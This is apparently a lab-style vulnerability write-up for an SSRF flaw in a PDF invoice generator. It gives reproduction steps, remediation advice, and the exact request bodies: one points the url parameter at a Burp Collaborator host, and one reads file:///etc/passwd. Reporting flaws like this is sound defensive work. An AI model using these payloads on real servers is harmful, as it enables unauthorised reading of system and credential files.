---
title: "PDF Generator - SSRF via External Content Fetch URL Parameter"
date: 2026-11-15
slug: "print"
categories: ["Server-Side Request Forgery"]
author: "Bhagirath Saxena"
cover:
  image: "cover.png"
  relative: true
description: "PDF Generator - SSRF via External Content Fetch URL Parameter Description Affected URL: https://print.pwnedbox.site/ The DocuGen application allows users to embed external content into invoices using..."
summary: "PDF Generator - SSRF via External Content Fetch URL Parameter Description Affected URL: https://print.pwnedbox.site/ The DocuGen application allows users to embed external content into invoices using..."
ShowToc: true
TocOpen: false
---
PDF Generator - SSRF via External Content Fetch URL Parameter

## Description
**Affected URL:** https://print.pwnedbox.site/
The DocuGen application allows users to embed external content into invoices
using the "Add External Content" feature. The `url` parameter sent in the
Fetch & Preview request is passed directly to a server-side HTTP request
without validating the destination or restricting allowed protocols.

This allows an attacker to supply arbitrary URLs including internal addresses
and local file paths, causing the server to make requests on their behalf —
a Server-Side Request Forgery (SSRF) vulnerability.

## Steps to Reproduce
1. Log in to DocuGen at https://print.pwnedbox.site/
2. Open any invoice (e.g. Invoice #INV-2024-001).
3. Scroll to the "Add External Content" section and enter any URL in
   the URL field, then click Fetch & Preview.
4. Intercept the request in Burp Suite. The POST request is sent to
   https://print.pwnedbox.site/ with the body:
   content_type=Company+Logo&url=https://google.com&fetch=1
5. Replace the url value with your Burp Collaborator URL:
   content_type=Company+Logo&url=https://5w2npt8ev7bc6ix412dung7ix930rsfh.oastify.com&fetch=1
6. Forward the request. Observe DNS and HTTP hits in Burp Collaborator,
   confirming server-side request execution (SSRF confirmed).
   The app also shows HTTP 200 in the Content Preview section.
7. Now replace url with a local file path:
   content_type=Company+Logo&url=file:///etc/passwd&fetch=1
8. Forward the request. The Raw Response section returns the full
   contents of /etc/passwd from the server.

## POC (Proof of Concept)
![](poc1.png)
![](poc2.png)
![](poc3.png)

## Impact
An attacker can read sensitive local files from the server using the
file:// protocol via the url parameter. The full contents of /etc/passwd
were retrieved, exposing all system user accounts. Further exploitation
could allow reading application config files or private keys stored on disk.

## Remediation
1. Block non-HTTP protocols — reject file://, gopher://, dict://
   in any user-supplied URL field.

2. Validate the url parameter against an allowlist of allowed public
   HTTPS destinations only.

3. After DNS resolution, block requests to private/internal IP ranges —
   127.0.0.1, 10.0.0.0/8, 192.168.0.0/16, 172.16.0.0/12.
